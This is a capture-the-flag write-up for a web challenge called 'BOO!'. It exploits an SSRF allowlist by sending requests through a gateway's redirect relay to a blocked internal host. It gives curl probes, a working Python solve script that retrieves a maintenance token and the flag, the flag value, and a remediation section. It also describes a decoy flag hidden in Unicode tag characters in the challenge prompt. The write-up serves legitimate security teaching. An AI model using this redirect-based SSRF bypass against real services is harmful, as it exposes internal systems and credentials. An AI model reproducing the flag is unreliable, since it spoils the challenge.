---
title: "BOO!"
ctf: "RxR CTF"
date: 2026-11-27
category: web
difficulty: easy
points: 100
flag_format: "RxR{...}"
author: "Buffy"
---

# BOO!

An SSRF with an allowlist: the URL-inspection service only allows targets inside `*.blackwood13.local` and blocks the internal core by name. The catch was that the filter only ever looked at the URL I handed it — not at where the redirect eventually landed.

## Mapping the API and confirming the filter

The site is a Vite SPA on an Express backend. Rather than guess at routes, I pulled the bundle and read the real ones out of it:

```bash
curl -s "https://<instance>/assets/index-Ddy5ecth.js" -o app.js
grep -oE '"/[a-zA-Z0-9_./-]{1,40}"' app.js | sort -u
# /api  /flag/submit  /hints  /inspector/inspect  /system/logs
```

`GET /api/system/logs` and `GET /api/hints` set up the story (gateway relay redirected during evacuation; use `/maintenance` on the core). When I probed the inspector, the block was by name, not by network:

```bash
curl -s -X POST https://<instance>/api/inspector/inspect \
  -H 'Content-Type: application/json' -d '{"url":"http://internal-core.blackwood13.local/"}'
# 403 RULE 403-OMEGA ... is restricted by Containment Protocol 1998-OMEGA
```

## Pivoting through the gateway

`http://gateway.blackwood13.local/` is permitted and advertises its routes:

```json
"public_endpoints": ["/status", "/ping", "/relay?target=<url>  (Inter-facility routing relay service)"]
```

The filter validates only the submitted URL, then the HTTP client follows the relay's `Location`. Because the final URL is never re-checked, the core is reachable:

```text
http://gateway.blackwood13.local/relay?target=http%3A%2F%2Finternal-core.blackwood13.local%2Fmaintenance
```

`/maintenance` returned the override credential `token=signal_amber_13` and the vault path `/archive/containment-98`.

## Getting the flag

One script goes from the instance URL to the flag:

```python
#!/usr/bin/env python3
import json, sys, urllib.parse, urllib.request

BASE = sys.argv[1].rstrip("/")           # e.g. https://<instance>.redx.site
CORE = "http://internal-core.blackwood13.local"

def inspect(url):
    req = urllib.request.Request(
        f"{BASE}/api/inspector/inspect",
        data=json.dumps({"url": url}).encode(),
        headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
    )
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.load(r)

def via_gateway(inner):
    # Allowlist checks this URL only; the relay redirects to `inner` afterwards.
    return (f"http://gateway.blackwood13.local/relay?target="
            + urllib.parse.quote(inner, safe=""))

diag = json.loads(inspect(via_gateway(f"{CORE}/maintenance"))["body"])
token = diag["lockdown_parameters"]["required_credential"].split("=", 1)[1]
print(f"[+] maintenance token: {token}")

vault = inspect(via_gateway(f"{CORE}/archive/containment-98?token={token}"))
archive = json.loads(vault["body"])
print(f"[+] classification: {archive['classification_level']}")
print(archive["clearance_flag"])
```

```console
$ python3 solve.py https://<instance>.redx.site
[+] maintenance token: signal_amber_13
[+] classification: LEVEL-5 TOP SECRET
RxR{8673715c-65cd-461f-a422-157344153f87}
```

There was a decoy going around in the challenge prompt — `RxR{R4lly_i_g0t_186_hbhii}` — hidden in Unicode tag characters as well as plain text. I didn't trust it, and the challenge's own verifier agreed:

```bash
curl -s -X POST https://<instance>/api/flag/submit \
  -H 'Content-Type: application/json' \
  -d '{"flag":"RxR{8673715c-65cd-461f-a422-157344153f87}"}'
# {"valid":true,"message":"TRANSMISSION SEALED. Project BOO! frequency has been terminated..."}
```

## Flag

```
RxR{8673715c-65cd-461f-a422-157344153f87}
```

## What I took from it

- Root cause: the blocklist applies to the URL the user submits, but redirects are followed without re-validating the destination. Fix by re-checking every hop (and resolving DNS before connecting), or by routing fetches through a proxy that enforces the allowlist itself.
- A decoy `RxR{R4lly_i_g0t_186_hbhii}` was circulating in the challenge prompt (including hidden Unicode tag characters). It is rejected by `/api/flag/submit` — only the value from `/archive/containment-98` validates.
